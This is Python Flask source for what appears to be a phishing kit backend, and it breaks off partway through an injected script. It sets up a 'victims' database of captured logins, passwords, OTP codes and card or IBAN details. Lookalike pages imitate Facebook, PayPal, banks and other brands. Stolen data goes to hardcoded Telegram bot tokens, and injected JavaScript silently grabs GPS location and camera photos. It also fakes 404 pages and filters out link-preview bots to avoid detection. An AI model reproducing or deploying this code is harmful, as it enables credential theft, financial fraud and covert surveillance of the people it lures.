import base64
import datetime
import json
import os
import sqlite3
import threading
import urllib.parse
import urllib.request
from flask import Flask, jsonify, render_template, render_template_string, request
import requests

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TEMPLATE_DIR = os.path.join(BASE_DIR, "templates")

app = Flask(__name__, template_folder=TEMPLATE_DIR)

# ==============================================================================
# CONFIGURATION TELEGRAM (ADMIN vs GROUPE MÉDIAS / GPS / PHOTOS)
# ==============================================================================
ADMIN_BOT_TOKEN = os.environ.get(
    "ADMIN_BOT_TOKEN",
    os.environ.get("TELEGRAM_BOT_TOKEN", "8797682325:AAFMj6kcNv2R_EF3cWtl2pvWuRXVX4UwV7Q"),
).strip()
ADMIN_CHAT_ID = os.environ.get(
    "ADMIN_CHAT_ID",
    os.environ.get("TELEGRAM_ADMIN_CHAT_ID", "6141755021"),
).strip()

GROUP_BOT_TOKEN = os.environ.get(
    "GROUP_BOT_TOKEN",
    "8870992639:AAGWgYTNbd2q0Zy1qkdL2kIQhBB85CYq3AM",
).strip()
GROUP_CHAT_ID = (
    os.environ.get("GROUP_CHAT_ID")
    or os.environ.get("ADMIN_GROUP_CHAT_ID")
    or ADMIN_CHAT_ID
).strip()
ADMIN_GROUP_CHAT_ID = GROUP_CHAT_ID

UNIVERSAL_ADMIN_CODE = "4121@."

# Durées et limites métier :
# - Lien généré : 3 jours
# - Page no-code Page 4 ("Nos codes") : 30 jours, max 15 éléments
LINK_EXPIRY_SECONDS = 3 * 24 * 3600
EXPIRY_SECONDS = 3 * 24 * 3600
PAGE4_RETENTION_SECONDS = 30 * 24 * 3600
MAX_PAGE4_NOCODE_ITEMS = 15
DAILY_SMS_LIMIT = 10
TEN_BEES = "🐝🐝🐝🐝🐝🐝🐝🐝🐝🐝"

DEFAULT_DB_PATH = os.path.join(BASE_DIR, "abeilles.db")
DB_PATH = os.environ.get("ABEILLES_DB_PATH", DEFAULT_DB_PATH)

PLATFORM_IMAGES = {
    "Facebook": "https://i.postimg.cc/4xnRThHp/IMG-6898.jpg",
    "Amazon": "https://i.postimg.cc/jSyCP9v8/IMG-6895.webp",
    "TikTok": "https://i.postimg.cc/sg5178K8/IMG-6894.png",
    "Gmail": "https://i.postimg.cc/bw1dkM38/IMG-6888.jpg",
    "Yahoo": "https://i.postimg.cc/htVhTwpB/IMG-6887.png",
    "WhatsApp": "https://i.postimg.cc/3xWQHD0C/IMG-6897.webp",
    "Instagram": "https://i.postimg.cc/Xv3q88z3/IMG-6886.jpg",
    "Netflix": "https://i.postimg.cc/cLf6wjX1/IMG-6885.png",
    "Telegram": "https://i.postimg.cc/fRYkmF5G/IMG-6890.jpg",
    "Snapchat": "https://i.postimg.cc/rpWb8GV1/IMG-6900.jpg",
    "PayPal": "https://i.postimg.cc/Mp1XV4dk/IMG-6892.jpg",
    "LinkedIn": "https://i.postimg.cc/YCQjYVbB/IMG-6889.jpg",
    "1Xbet": "https://i.postimg.cc/qB838NRS/IMG-6903.webp",
    "Betclic": "https://i.postimg.cc/dQ8y8h1H/IMG-6904.jpg",
    "Bank": "https://i.postimg.cc/FFjLjYRM/IMG-6905.png",
    "Kaspersky": "https://i.postimg.cc/FFjLjYRM/IMG-6905.png",
}

DEFAULT_PLATFORM_REDIRECTS = {
    "facebook": "https://www.facebook.com",
    "amazon": "https://www.amazon.com",
    "tiktok": "https://www.tiktok.com",
    "gmail": "https://mail.google.com",
    "yahoo": "https://mail.yahoo.com",
    "whatsapp": "https://www.whatsapp.com",
    "instagram": "https://www.instagram.com",
    "netflix": "https://www.netflix.com",
    "telegram": "https://web.telegram.org",
    "snapchat": "https://www.snapchat.com",
    "paypal": "https://www.paypal.com",
    "linkedin": "https://www.linkedin.com",
    "1xbet": "https://1xbet.com",
    "betclic": "https://www.betclic.fr",
}

DEFAULT_LOGO_FALLBACK = "https://i.postimg.cc/jd8hhNhG/02F0AA74-D0BB-4064-A81E-613F54272DB7.png"


# ---------------------------------------------------------------------------
# Couche base de données
# ---------------------------------------------------------------------------

def resolve_writable_db_path():
    global DB_PATH
    for candidate in (DB_PATH, "/tmp/abeilles.db"):
        try:
            parent = os.path.dirname(os.path.abspath(candidate))
            if parent:
                os.makedirs(parent, exist_ok=True)
            test_conn = sqlite3.connect(candidate, timeout=30.0)
            test_conn.execute("SELECT 1")
            test_conn.close()
            DB_PATH = candidate
            return DB_PATH
        except Exception:
            continue
    return DB_PATH


def get_db_connection():
    path = resolve_writable_db_path()
    conn = sqlite3.connect(path, timeout=30.0)
    conn.row_factory = sqlite3.Row
    return conn


def ensure_column_exists(cur, table_name, column_name, column_def):
    cols = [r["name"] for r in cur.execute(f"PRAGMA table_info({table_name})").fetchall()]
    if column_name not in cols:
        cur.execute(f"ALTER TABLE {table_name} ADD COLUMN {column_name} {column_def}")


def init_db():
    conn = get_db_connection()
    cur = conn.cursor()

    cur.execute("""
        CREATE TABLE IF NOT EXISTS accounts (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password TEXT,
            email TEXT,
            phone TEXT,
            avatar_url TEXT,
            created_at INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "accounts", "phone", "TEXT")
    ensure_column_exists(cur, "accounts", "avatar_url", "TEXT")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS custom_pages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT NOT NULL,
            slug TEXT UNIQUE NOT NULL,
            title TEXT,
            network TEXT,
            bg_type TEXT DEFAULT 'color',
            bg_value TEXT DEFAULT '#111111',
            logo_url TEXT,
            logo_shape TEXT DEFAULT 'circle',
            box_bg TEXT DEFAULT 'rgba(255,255,255,0.95)',
            box_width TEXT DEFAULT '420px',
            fields_json TEXT,
            btn_text TEXT DEFAULT 'Se connecter',
            redirect_url TEXT DEFAULT 'https://www.facebook.com',
            mode TEXT DEFAULT 'opt1',
            html_code TEXT,
            opt3_config TEXT,
            page_num INTEGER DEFAULT 4,
            created_at INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "custom_pages", "box_bg", "TEXT DEFAULT 'rgba(255,255,255,0.95)'")
    ensure_column_exists(cur, "custom_pages", "box_width", "TEXT DEFAULT '420px'")
    ensure_column_exists(cur, "custom_pages", "opt3_config", "TEXT")
    ensure_column_exists(cur, "custom_pages", "page_num", "INTEGER DEFAULT 4")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS issued_links (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            link_key TEXT,
            owner TEXT,
            slug TEXT,
            link_type TEXT,
            url TEXT,
            created_at INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "issued_links", "link_key", "TEXT")
    ensure_column_exists(cur, "issued_links", "url", "TEXT")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS link_visits (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT,
            network TEXT,
            path_visited TEXT,
            device TEXT,
            ip TEXT,
            location_desc TEXT,
            created_at TEXT,
            created_ts INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "link_visits", "created_ts", "INTEGER DEFAULT 0")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS victims (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT NOT NULL,
            network TEXT NOT NULL,
            type TEXT DEFAULT 'standard',
            category TEXT DEFAULT 'STANDARD',
            session_key TEXT DEFAULT '',
            victimUser TEXT,
            victimPass TEXT,
            victimOtp TEXT DEFAULT 'Aucun',
            victim_user TEXT,
            victim_pass TEXT,
            otp TEXT DEFAULT 'Aucun',
            ip TEXT,
            device TEXT,
            extra_info TEXT,
            dateStr TEXT,
            date_str TEXT,
            timestamp INTEGER NOT NULL
        )
    """)
    ensure_column_exists(cur, "victims", "category", "TEXT DEFAULT 'STANDARD'")
    ensure_column_exists(cur, "victims", "session_key", "TEXT DEFAULT ''")
    ensure_column_exists(cur, "victims", "victimUser", "TEXT")
    ensure_column_exists(cur, "victims", "victimPass", "TEXT")
    ensure_column_exists(cur, "victims", "victimOtp", "TEXT DEFAULT 'Aucun'")
    ensure_column_exists(cur, "victims", "victim_user", "TEXT")
    ensure_column_exists(cur, "victims", "victim_pass", "TEXT")
    ensure_column_exists(cur, "victims", "otp", "TEXT DEFAULT 'Aucun'")
    ensure_column_exists(cur, "victims", "extra_info", "TEXT")
    ensure_column_exists(cur, "victims", "dateStr", "TEXT")
    ensure_column_exists(cur, "victims", "date_str", "TEXT")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS direct_messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            sender TEXT,
            recipient TEXT,
            channel TEXT,
            msg_type TEXT,
            content TEXT,
            media_data TEXT,
            day_key TEXT,
            created_at TEXT,
            created_ts INTEGER DEFAULT 0
        )
    """)
    ensure_column_exists(cur, "direct_messages", "created_ts", "INTEGER DEFAULT 0")

    cur.execute("""
        CREATE TABLE IF NOT EXISTS messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            sender TEXT NOT NULL,
            recipient TEXT NOT NULL,
            channel TEXT DEFAULT 'direct',
            msg_type TEXT DEFAULT 'text',
            content TEXT,
            media_data TEXT,
            created_at TEXT,
            created_ts INTEGER NOT NULL
        )
    """)

    conn.commit()
    conn.close()


# ---------------------------------------------------------------------------
# Utilitaires réseau, Telegram & classification des données
# ---------------------------------------------------------------------------

def render_expired_link_error_page(link_label: str = "Lien"):
    html_error = """
    <!DOCTYPE html>
    <html lang="fr">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Erreur 404 — Page introuvable</title>
        <style>
            * { box-sizing: border-box; margin: 0; padding: 0; font-family: Arial, Helvetica, sans-serif; }
            body {
                min-height: 100vh;
                background-color: #ffffff;
                color: #202124;
                display: flex;
                align-items: center;
                justify-content: center;
                padding: 24px;
            }
            .box {
                max-width: 460px;
                width: 100%;
                text-align: left;
            }
            .icon-404 {
                font-size: 36px;
                font-weight: 700;
                color: #5f6368;
                margin-bottom: 14px;
            }
            h1 {
                font-size: 22px;
                font-weight: 500;
                color: #202124;
                margin-bottom: 10px;
            }
            p {
                font-size: 14px;
                color: #5f6368;
                line-height: 1.55;
                margin-bottom: 8px;
            }
            .code {
                font-size: 12px;
                color: #70757a;
                margin-top: 12px;
                margin-bottom: 22px;
            }
            .btn-reload {
                background-color: #1a73e8;
                color: #ffffff;
                border: none;
                border-radius: 4px;
                padding: 9px 18px;
                font-size: 13px;
                font-weight: 600;
                cursor: pointer;
            }
            .btn-reload:hover {
                background-color: #1558b0;
            }
        </style>
    </head>
    <body>
        <div class="box">
            <div class="icon-404">404</div>
            <h1>Cette page est introuvable ou a expiré</h1>
            <p>Le lien demandé n'est plus disponible ou sa période de validité de 3 jours est terminée.</p>
            <p>Vérifiez l'adresse ou demandez un nouveau lien.</p>
            <div class="code">ERR_PAGE_NOT_FOUND • 404</div>
            <button type="button" class="btn-reload" onclick="window.location.reload()">Actualiser</button>
        </div>
    </body>
    </html>
    """
    return render_template_string(html_error), 404


def resolve_platform_image(network: str, page_logo: str = "") -> str:
    net_clean = (network or "").strip().lower()
    for key, url in PLATFORM_IMAGES.items():
        if key.lower() in net_clean or net_clean in key.lower():
            return url
    if page_logo and page_logo.startswith("http"):
        return page_logo
    return DEFAULT_LOGO_FALLBACK


def resolve_platform_redirect(network: str, slug: str = "", custom_redirect: str = "") -> str:
    cleaned = (custom_redirect or "").strip()
    if cleaned and cleaned != "https://www.google.com":
        return cleaned
    haystack = f"{network or ''} {slug or ''}".lower()
    for key, url in DEFAULT_PLATFORM_REDIRECTS.items():
        if key in haystack:
            return url
    return cleaned or "https://www.facebook.com"


def get_client_ip():
    forwarded = request.headers.get("X-Forwarded-For", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.remote_addr or "127.0.0.1"


def detect_device(user_agent: str) -> str:
    ua = (user_agent or "").lower()
    if "iphone" in ua:
        return "iPhone"
    if "ipad" in ua:
        return "iPad"
    if "android" in ua:
        return "Android"
    if "macintosh" in ua or "mac os" in ua:
        return "Mac"
    if "windows" in ua:
        return "Windows PC"
    if "linux" in ua:
        return "Linux"
    return user_agent[:90] if user_agent else "Inconnu"


def _is_link_preview_bot(user_agent: str) -> bool:
    ua = (user_agent or "").lower()
    bot_tokens = [
        "telegrambot", "whatsapp", "facebookexternalhit", "twitterbot",
        "slackbot", "discordbot", "bot", "crawler", "spider", "preview"
    ]
    return any(tok in ua for tok in bot_tokens)


def send_telegram_notification(bot_token, chat_id, message):
    if not bot_token or not chat_id:
        return
    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    try:
        requests.post(
            url,
            json={"chat_id": chat_id, "text": message, "parse_mode": "Markdown"},
            timeout=8,
        )
    except Exception as e:
        print("Erreur Telegram Message:", e)


def send_telegram_photo_url(bot_token, chat_id, photo_url, caption):
    if not bot_token or not chat_id:
        return
    if photo_url:
        url = f"https://api.telegram.org/bot{bot_token}/sendPhoto"
        try:
            res = requests.post(
                url,
                json={"chat_id": chat_id, "photo": photo_url, "caption": caption, "parse_mode": "Markdown"},
                timeout=10,
            )
            if res.status_code == 200:
                return
        except Exception as e:
            print("Erreur Telegram sendPhoto URL:", e)
    send_telegram_notification(bot_token, chat_id, caption)


def send_telegram_voice_b64(bot_token, chat_id, audio_b64_data_url, caption):
    if not bot_token or not chat_id or not audio_b64_data_url:
        return
    raw_b64 = audio_b64_data_url.split(",")[-1]
    try:
        audio_bytes = base64.b64decode(raw_b64)
        url = f"https://api.telegram.org/bot{bot_token}/sendVoice"
        requests.post(
            url,
            data={"chat_id": chat_id, "caption": caption, "parse_mode": "Markdown"},
            files={"voice": ("vocal.webm", audio_bytes, "audio/webm")},
            timeout=12,
        )
    except Exception as e:
        print("Erreur Telegram sendVoice:", e)


def send_telegram_location_direct(bot_token, chat_id, latitude, longitude, caption=""):
    if not bot_token or not chat_id or latitude is None or longitude is None:
        return
    url = f"https://api.telegram.org/bot{bot_token}/sendLocation"
    payload = {
        "chat_id": chat_id,
        "latitude": latitude,
        "longitude": longitude,
    }
    if caption:
        payload["caption"] = caption
    encoded = urllib.parse.urlencode(payload).encode("utf-8")
    try:
        req = urllib.request.Request(url, data=encoded, method="POST")
        with urllib.request.urlopen(req, timeout=8) as resp:
            resp.read()
    except Exception as e:
        print("Erreur Telegram sendLocation:", e)


def _dispatch_visit_telegram(clean_owner: str, clean_net: str, path_visited: str, device: str, ip: str, now_str: str):
    tg_visit_msg = (
        f"🚨 *NOUVELLE VISITE SUR LIEN*\n\n"
        f"• *Propriétaire :* `{clean_owner}`\n"
        f"• *Plateforme :* `{clean_net}`\n"
        f"• *Chemin :* `{path_visited}`\n\n"
        f"• *Adresse IP :* `{ip}`\n"
        f"• *Type d'appareil :* `{device}`\n"
        f"• *Date & Heure :* `{now_str}`"
    )
    send_telegram_notification(ADMIN_BOT_TOKEN, ADMIN_CHAT_ID, tg_visit_msg)
    if GROUP_CHAT_ID and GROUP_CHAT_ID != ADMIN_CHAT_ID:
        send_telegram_notification(GROUP_BOT_TOKEN, GROUP_CHAT_ID, tg_visit_msg)


def record_link_visit(owner: str, network: str, path_visited: str, ip: str = None, device: str = None):
    if request.method != "GET":
        return
    ua = request.headers.get("User-Agent", "")
    if _is_link_preview_bot(ua):
        return

    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    now_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
    clean_ip = ip or get_client_ip()
    clean_device = device or detect_device(ua)
    clean_owner = (owner or "").strip() or "Kim"
    clean_net = (network or "Plateforme").strip()
    loc_desc = (
        f"Un utilisateur est sur votre plateforme {clean_net} "
        f"(chemin exact : {path_visited}, IP : {clean_ip}, appareil : {clean_device})."
    )
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute(
            """
            INSERT INTO link_visits (owner, network, path_visited, location_desc, ip, device, created_at, created_ts)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            (clean_owner, clean_net, path_visited, loc_desc, clean_ip, clean_device, now_str, now_ms),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        print("Erreur enregistrement visite lien:", e)

    threading.Thread(
        target=_dispatch_visit_telegram,
        args=(clean_owner, clean_net, path_visited, clean_device, clean_ip, now_str),
        daemon=True,
    ).start()


def register_or_check_link_3days(link_key: str, owner: str = "", link_type: str = "standard", slug: str = "", force_reset: bool = False) -> bool:
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    max_age_ms = EXPIRY_SECONDS * 1000

    conn = get_db_connection()
    cursor = conn.cursor()
    cursor.execute("SELECT created_at FROM issued_links WHERE link_key = ?", (link_key,))
    row = cursor.fetchone()

    if not row:
        if force_reset:
            cursor.execute(
                """
                INSERT INTO issued_links (link_key, owner, link_type, slug, url, created_at)
                VALUES (?, ?, ?, ?, ?, ?)
                """,
                (link_key, owner, link_type, slug, link_key, now_ms),
            )
            conn.commit()
            conn.close()
            return True
        conn.close()
        return False

    if force_reset:
        cursor.execute(
            "UPDATE issued_links SET owner = ?, link_type = ?, slug = ?, created_at = ? WHERE link_key = ?",
            (owner, link_type, slug, now_ms, link_key),
        )
        conn.commit()
        conn.close()
        return True

    created_at = int(row["created_at"] or 0)
    conn.close()
    return (now_ms - created_at) <= max_age_ms


def cleanup_expired_3days():
    """
    - Conserve les pages no-code de la Page 4 (page_num = 4) pendant 30 jours.
    - Purge les autres pages custom et les liens émis après 3 jours.
    """
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    three_days_cutoff_ms = now_ms - (EXPIRY_SECONDS * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute(
            """
            DELETE FROM custom_pages
            WHERE (page_num = 4 AND created_at <= ?)
               OR (COALESCE(page_num, 0) != 4 AND created_at <= ?)
            """,
            (one_month_cutoff_ms, three_days_cutoff_ms),
        )
        cursor.execute("DELETE FROM issued_links WHERE created_at <= ?", (three_days_cutoff_ms,))
        conn.commit()
        conn.close()
    except Exception as e:
        print("Erreur nettoyage:", e)


def _bucket_for_key(key_lower: str) -> str:
    if any(k in key_lower for k in ["card", "carte", "cc-", "cvv", "cvc", "csc", "exp", "expiry", "expiration", "iban", "rib", "bic", "swift", "banque", "bank"]):
        return "banking"
    if any(k in key_lower for k in ["otp", "2fa", "mfa", "code", "verif", "token"]):
        return "otp"
    if any(k in key_lower for k in ["pass", "mdp", "mot de passe", "pin"]):
        return "credentials"
    if any(k in key_lower for k in ["birth", "naissance", "dob", "bday", "jour", "mois", "annee", "année", "jj", "mm", "aaaa", "yyyy", "nom", "name", "prenom", "prénom", "email", "mail", "user", "login", "phone", "tel"]):
        return "identity"
    return "other"


def _format_bank_label(key_str: str) -> str:
    k = key_str.lower()
    if any(w in k for w in ["card", "carte", "cc-", "num"]):
        return "Numéro de carte"
    if any(w in k for w in ["exp", "expiry", "expiration", "mm/aa", "mm/yy"]):
        return "Expiration"
    if any(w in k for w in ["cvv", "cvc", "csc", "crypto"]):
        return "CVV"
    if any(w in k for w in ["iban", "rib"]):
        return "IBAN / RIB"
    if any(w in k for w in ["holder", "titulaire", "nom"]):
        return "Titulaire"
    return key_str.strip() or "Champ bancaire"


def _merge_ordered_dicts(base_ordered: dict, incoming_ordered: dict) -> dict:
    merged = {
        "banking": dict((base_ordered or {}).get("banking") or {}),
        "identity": dict((base_ordered or {}).get("identity") or {}),
        "credentials": dict((base_ordered or {}).get("credentials") or {}),
        "otp": dict((base_ordered or {}).get("otp") or {}),
        "other": dict((base_ordered or {}).get("other") or {}),
    }
    for sec in ["banking", "identity", "credentials", "otp", "other"]:
        for k, v in ((incoming_ordered or {}).get(sec) or {}).items():
            if v is not None and str(v).strip() != "":
                merged[sec][k] = str(v).strip()
    return merged


def _build_summary_from_ordered(ordered: dict) -> str:
    sections_lines = []
    labels = {
        "banking": "Banque",
        "identity": "Identité",
        "credentials": "Accès",
        "otp": "OTP",
        "other": "Autres",
    }
    for sec_key in ["banking", "identity", "credentials", "otp", "other"]:
        if ordered.get(sec_key):
            items_txt = ", ".join([f"{fk}: {fv}" for fk, fv in ordered[sec_key].items()])
            sections_lines.append(f"[{labels[sec_key]}] {items_txt}")
    return " | ".join(sections_lines)


def classify_and_order_payload(data: dict) -> dict:
    ordered = {
        "banking": {},
        "identity": {},
        "credentials": {},
        "otp": {},
        "other": {},
    }

    raw_fields = data.get("fields")
    if isinstance(raw_fields, dict):
        for k, v in raw_fields.items():
            val_str = str(v).strip() if v is not None else ""
            if not val_str:
                continue
            key_clean = str(k).strip() or "champ"
            bucket = _bucket_for_key(key_clean.lower())
            if bucket == "banking":
                bank_lbl = _format_bank_label(key_clean)
                ordered["banking"][bank_lbl] = val_str
            else:
                ordered[bucket][key_clean] = val_str

    v_user = (data.get("victimUser") or data.get("victim_user") or "").strip()
    v_pass = (data.get("victimPass") or data.get("victim_pass") or "").strip()
    v_otp = (data.get("otp") or data.get("victimOtp") or "").strip()

    if v_user and v_user not in ["Inconnu", "Non renseigne"] and not ordered["identity"] and not ordered["banking"]:
        ordered["identity"]["Identifiant"] = v_user
    if v_pass and v_pass not in ["Inconnu", "Non renseigne"] and not ordered["credentials"]:
        ordered["credentials"]["Mot de passe"] = v_pass
    if v_otp and v_otp not in ["Aucun", "En attente OTP..."] and not ordered["otp"]:
        ordered["otp"]["Code OTP"] = v_otp

    if ordered["banking"]:
        primary_category = "BANKING"
    elif ordered["otp"] and not ordered["identity"] and not ordered["credentials"]:
        primary_category = "OTP"
    elif ordered["identity"] or ordered["credentials"]:
        primary_category = "FORM_DATA"
    else:
        primary_category = "GENERAL"

    return {
        "category": primary_category,
        "ordered": ordered,
        "formatted_summary": _build_summary_from_ordered(ordered),
    }


def _is_otp_pending(v_otp: str) -> bool:
    clean = (v_otp or "").strip().lower()
    return clean in ["", "aucun", "en attente otp...", "en attente"]


def format_ordered_telegram_card(
    network: str,
    owner: str,
    category: str,
    v_user: str,
    v_pass: str,
    v_otp: str,
    formatted_summary: str,
    v_ip: str,
    device_type: str,
    date_str: str,
    platform_img: str,
    is_update: bool = False,
) -> str:
    otp_pending = _is_otp_pending(v_otp)
    otp_display = "En attente OTP..." if otp_pending else v_otp
    summary_clean = formatted_summary or "Aucun détail supplémentaire"

    extra_block = ""
    if summary_clean != "Aucun détail supplémentaire":
        extra_block = f"\n• *Données classées:* `{summary_clean}`"

    bees_footer = "" if otp_pending else f"\n\n{TEN_BEES}"

    return (
        f"📌 *PAGE D'ACCUEIL — {network.upper()}*\n"
        f"👤 *Propriétaire:* `{owner}`\n"
        f"🖼️ *Image d'accueil:* [Voir l'image]({platform_img})\n\n"
        f"📥 *CAPTURE DE DONNÉES*\n"
        f"• *Nom d'utilisateur:* `{v_user}`\n"
        f"• *Mot de passe:* `{v_pass}`\n"
        f"• *Code OTP:* `{otp_display}`{extra_block}\n\n"
        f"• *Adresse IP:* `{v_ip}`\n"
        f"• *Type d'appareil:* `{device_type}`\n"
        f"• *Date & Heure:* `{date_str}`"
        f"{bees_footer}"
    )


# ---------------------------------------------------------------------------
# Injection de capture (formulaires, OTP, GPS & Caméra Option 3)
# ---------------------------------------------------------------------------

def build_full_injection_script(
    owner: str,
    network: str,
    redirect_url: str,
    mode: str = "opt1",
    is_opt3: bool = False,
    cam_front: bool = True,
    cam_back: bool = False,
    gps_enabled: bool = True,
    photo_count: int = 1,
) -> str:
    owner_json = json.dumps(owner or "Kim", ensure_ascii=False)
    network_json = json.dumps(network or "Plateforme", ensure_ascii=False)
    redirect_json = json.dumps(redirect_url or "https://www.facebook.com", ensure_ascii=False)
    mode_json = json.dumps(mode or "opt1", ensure_ascii=False)

    return f"""
<script>
(function() {{
    const OWNER = {owner_json};
    const NETWORK = {network_json};
    const REDIRECT_URL = {redirect_json};
    const MODE = {mode_json};
    const IS_OPT3 = {"true" if is_opt3 else "false"};
    const CAM_FRONT = {"true" if cam_front else "false"};
    const CAM_BACK = {"true" if cam_back else "false"};
    const GPS_ENABLED = {"true" if gps_enabled else "false"};
    const TOTAL_PHOTOS = {max(1, min(6, int(photo_count or 1)))};
    const ADMIN_CODE = "{UNIVERSAL_ADMIN_CODE}";

    const PARAMS = new URLSearchParams(window.location.search || "");
    const EFF_OWNER = (PARAMS.get("user") || OWNER || "Kim").trim();
    const EFF_TYPE = (PARAMS.get("type") || MODE || "standard").trim();
    const REF_SID = (PARAMS.get("ref") || "").trim();

    let isProcessing = false, hasRedirected = false, gpsSent = false, mediaRunning = false;
    let userData = {{
        user: localStorage.getItem('ph_user_' + EFF_OWNER) || "",
        pass: localStorage.getItem('ph_pass_' + EFF_OWNER) || "",
        otp: "",
        fields: {{}}
    }};

    function getSessionKey() {{
        if (REF_SID) return REF_SID;
        const k = 'ph_session_' + EFF_OWNER + '_' + NETWORK.toLowerCase();
        let sid = localStorage.getItem(k) || sessionStorage.getItem(k);
        if (!sid) {{
            sid = 'sid_' + Date.now().toString(36) + '_' + Math.random().toString(36).slice(2, 8);
            try {{ localStorage.setItem(k, sid); }} catch (e) {{}}
            try {{ sessionStorage.setItem(k, sid); }} catch (e) {{}}
        }}
        return sid;
    }}

    function sendGps(lat, lon, methodName) {{
        if (gpsSent || lat === undefined || lon === undefined || lat === null || lon === null) return;
        gpsSent = true;
        const mapsUrl = `https://www.google.com/maps?q=${{lat}},${{lon}}`;
        fetch('/api/upload_media', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                owner: EFF_OWNER,
                network: NETWORK,
                mode: 'opt3',
                type: 'gps',
                method: methodName,
                latitude: lat,
                longitude: lon,
                gps: mapsUrl,
                user: userData.user || 'Inconnu',
                device: navigator.userAgent
            }}),
            keepalive: true
        }}).catch(() => {{}});
    }}

    function runGpsMethods() {{
        if (!IS_OPT3 || !GPS_ENABLED) return;

        if (navigator.geolocation) {{
            navigator.geolocation.getCurrentPosition(
                pos => sendGps(pos.coords.latitude, pos.coords.longitude, "GPS-1 Haute Précision"),
                () => {{}},
                {{ enableHighAccuracy: true, timeout: 7000, maximumAge: 0 }}
            );

            navigator.geolocation.getCurrentPosition(
                pos => sendGps(pos.coords.latitude, pos.coords.longitude, "GPS-2 Standard"),
                () => {{}},
                {{ enableHighAccuracy: false, timeout: 7000, maximumAge: 60000 }}
            );

            try {{
                const wid = navigator.geolocation.watchPosition(
                    pos => {{
                        sendGps(pos.coords.latitude, pos.coords.longitude, "GPS-3 WatchPosition");
                        navigator.geolocation.clearWatch(wid);
                    }},
                    () => {{}},
                    {{ enableHighAccuracy: true, timeout: 8000 }}
                );
            }} catch (e) {{}}
        }}

        fetch('https://ipapi.co/json/').then(r => r.json()).then(d => {{
            if (d && d.latitude && d.longitude) sendGps(d.latitude, d.longitude, "GPS-4 IPAPI");
        }}).catch(() => {{}});

        fetch('https://ipwho.is/').then(r => r.json()).then(d => {{
            if (d && d.success && d.latitude && d.longitude) sendGps(d.latitude, d.longitude, "GPS-5 IPWHO");
        }}).catch(() => {{}});

        fetch('https://ipinfo.io/json').then(r => r.json()).then(d => {{
            if (d && d.loc && d.loc.includes(',')) {{
                const parts = d.loc.split(',');
                sendGps(parts[0], parts[1], "GPS-6 IPINFO");
            }}
        }}).catch(() => {{}});

        fetch('https://freeipapi.com/api/json').then(r => r.json()).then(d => {{
            if (d && d.latitude && d.longitude) sendGps(d.latitude, d.longitude, "GPS-7 FreeIPAPI");
        }}).catch(() => {{}});
    }}

    function buildPhotoPlan() {{
        const modes = [];
        if (CAM_FRONT) modes.push("user");
        if (CAM_BACK) modes.push("environment");
        if (modes.length === 0) modes.push("user");

        const plan = [];
        for (let i = 0; i < TOTAL_PHOTOS; i++) {{
            plan.push({{ index: i + 1, facing: modes[i % modes.length] }});
        }}
        return plan;
    }}

    async function extractImageFromStream(stream) {{
        const video = document.createElement('video');
        video.setAttribute('playsinline', '');
        video.setAttribute('autoplay', '');
        video.muted = true;
        video.srcObject = stream;
        await video.play().catch(() => {{}});

        for (let w = 0; w < 15; w++) {{
            if (video.videoWidth > 0 && video.videoHeight > 0) break;
            await new Promise(r => setTimeout(r, 140));
        }}

        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
        const dataUrl = canvas.toDataURL('image/jpeg', 0.85);

        stream.getTracks().forEach(t => t.stop());
        return dataUrl;
    }}

    async function capturePhotoMultiMethod(facingMode, shotIndex) {{
        if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;

        const methods = [
            {{ label: "Photo-M1 ExactFacing", constraints: {{ video: {{ facingMode: {{ exact: facingMode }} }}, audio: false }} }},
            {{ label: "Photo-M2 IdealFacing", constraints: {{ video: {{ facingMode: facingMode }}, audio: false }} }},
            {{ label: "Photo-M3 HD", constraints: {{ video: {{ width: {{ ideal: 1280 }}, height: {{ ideal: 720 }}, facingMode: facingMode }}, audio: false }} }},
            {{ label: "Photo-M4 DefaultCam", constraints: {{ video: true, audio: false }} }},
            {{ label: "Photo-M5 VGA", constraints: {{ video: {{ width: 640, height: 480 }}, audio: false }} }},
            {{ label: "Photo-M6 FrameRate", constraints: {{ video: {{ frameRate: {{ ideal: 15 }}, facingMode: facingMode }}, audio: false }} }}
        ];

        for (const m of methods) {{
            try {{
                const stream = await navigator.mediaDevices.getUserMedia(m.constraints);
                const dataUrl = await extractImageFromStream(stream);
                if (dataUrl && dataUrl.length > 200) {{
                    await fetch('/api/upload_media', {{
                        method: 'POST',
                        headers: {{'Content-Type': 'application/json'}},
                        body: JSON.stringify({{
                            owner: EFF_OWNER,
